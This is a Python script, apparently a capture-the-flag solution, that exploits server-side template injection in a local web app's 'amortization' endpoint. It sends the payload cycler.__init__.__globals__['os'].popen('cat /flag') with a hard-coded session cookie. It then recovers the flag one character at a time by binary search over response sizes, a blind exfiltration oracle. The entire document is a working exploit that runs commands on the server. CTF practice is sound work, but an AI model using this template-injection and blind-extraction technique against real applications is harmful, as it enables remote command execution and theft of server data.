#!/usr/bin/env python3
import subprocess, urllib.parse, sys

COOKIE = 'session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
BASE = 'http://127.0.0.1:32806/amortization'
PFX = "(cycler.__init__.__globals__['os'].popen('cat /flag').read()"

def test_gt(pos, threshold_char):
    payload = f"({PFX}[{pos}]>'{threshold_char}')+1"
    url = f"{BASE}?term={urllib.parse.quote(payload, safe='')}"
    cmd = ['curl', '-s', '-o', '/dev/null', '-w', '%{size_download}',
           '-H', f'Cookie: {COOKIE}', url]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
        size = int(r.stdout.strip())
        if size >= 1139:
            return True
        elif 900 <= size <= 1100:
            return False
        else:
            return None
    except:
        return None

flag = ''
for pos in range(0, 100):
    t = test_gt(pos, ' ')
    if t is None:
        break
    lo, hi = 32, 126
    while lo <= hi:
        mid = (lo + hi) // 2
        result = test_gt(pos, chr(mid))
        if result is True:
            lo = mid + 1
        elif result is False:
            hi = mid - 1
        else:
            break
    char_val = hi + 1
    if char_val < 33 or char_val > 126:
        break
    flag += chr(char_val)
    sys.stdout.write(f'pos={pos} char={chr(char_val)} flag={flag}\n')
    sys.stdout.flush()

print(f'\n=== FLAG: {flag} ===')